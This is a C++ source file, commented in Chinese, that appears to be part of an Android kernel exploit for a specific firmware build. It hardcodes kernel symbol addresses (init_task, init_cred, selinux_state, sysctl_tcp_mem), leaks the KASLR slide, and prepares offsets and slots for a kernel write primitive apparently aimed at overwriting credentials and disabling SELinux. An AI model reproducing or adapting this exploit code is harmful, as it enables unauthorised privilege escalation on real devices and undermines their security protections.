#include "const.h"
#include "tools.h"
#include "selinux/const.h"
#include "prim2/prim2.h"
static Print print("地址");
void real_addr() {
    // XYAO-W00 104.2.0.248 镜像 vmlinux-to-elf 恢复的 kallsyms（工作假设：与 4.2.0.251 同布局）
    LINK_DATA_START  = 0xffffffc012f63000UL;
    LINK_DATA_END    = 0xffffffc013af0000UL;   // _end
    LINK_BSS_START   = 0xffffffc013586008UL;   // __bss_start
    LINK_BSS_STOP    = 0xffffffc013ae33e0UL;   // __bss_stop
    LINK_INIT_TASK   = 0xffffffc0134f3180UL;
    LINK_INIT_CRED   = 0xffffffc0133a7c18UL;
    LINK_TCPMEM_DATA = 0xffffffc0134ab538UL;   // ipv4_table[4].data
    LINK_SYSCTL_TCP_MEM = 0xffffffc012f96678UL; // sysctl_tcp_mem
    LINK_SELINUX_STATE = 0xffffffc013731c68UL; // selinux_state
    LINK_LOCK_START = LINK_BSS_START;
    LINK_TEXTOFF = 0;
    WAITER_IDX = 54;
    STORE_PATH = "/data/local/tmp/erblk";
    print.dbg("已载入 XYAO-W00 104.2.0.248 符号基址表");
}

void init_addrs() {
    //改成真机地址
    if (getenv("REAL")) {
        real_addr();
    }
    //选槽
    bool slot_given = false;
    if (auto sl = getenv("SLOT")) {
        SLOT = std::stoul(sl);
        slot_given = true;
    }

    //泄露KASLR偏移
    bool slide_given = false;
    if (auto s = getenv("SLIDE")) {
        slide = std::stoul(s, nullptr, 16);
        slide_given = true;
    } else {
        leak_slide();
    }

    //VICTIM PAYLOAD LOCK WAITER及其布局由写原语方法运行时设置
    unsigned long shift_all = 0;
    if (auto sa = getenv("SHIFT_ALL")) {
        shift_all = std::stoul(sa, nullptr, 16);
        LINK_DATA_START += shift_all; LINK_DATA_END += shift_all; LINK_BSS_START += shift_all; LINK_BSS_STOP += shift_all;
        LINK_INIT_TASK += shift_all; LINK_LOCK_START += shift_all; LINK_TCPMEM_DATA += shift_all; LINK_SYSCTL_TCP_MEM += shift_all;
        LINK_INIT_CRED += shift_all; LINK_SELINUX_STATE += shift_all; LINK_INIT_THREAD_UNION += shift_all;
        LINK_UserReserveKbytes_DATA += shift_all; LINK_AdminReserveKbytes_DATA += shift_all;
    }
    if (auto sd = getenv("SHIFT_TCPMEM")) {
        LINK_TCPMEM_DATA += std::stoul(sd, nullptr, 16);
        print("自定义偏移: LINK_TCPMEM_DATA=", ultohex(LINK_TCPMEM_DATA, true));
    }
    INIT_TASK = LINK_INIT_TASK + slide;    // &init_task

    if (!getenv("LEAK_ONLY")) {
        print("目标基线=XYAO-W00 (4.2.0.251) | SLIDE=", ultohex(slide, true),
              (slide_given ? " (用户传入)" : " (KASLR实时推算)"),
              " | SLOT=", SLOT, (slot_given ? "" : " (默认)"),
              " | SHIFT_ALL=+", ultohex(shift_all, true));
        print.dbg("运行时关键符号: init_task=", ultohex(INIT_TASK, true),
                  " selinux_state=", ultohex(LINK_SELINUX_STATE + slide, true),
                  " slot_base=", ultohex(LINK_LOCK_START + slide, true));
    }

    static_assert(std::atomic<int>::is_always_lock_free);
    static_assert(std::atomic<bool>::is_always_lock_free);
    static_assert(std::atomic<unsigned long>::is_always_lock_free);
}
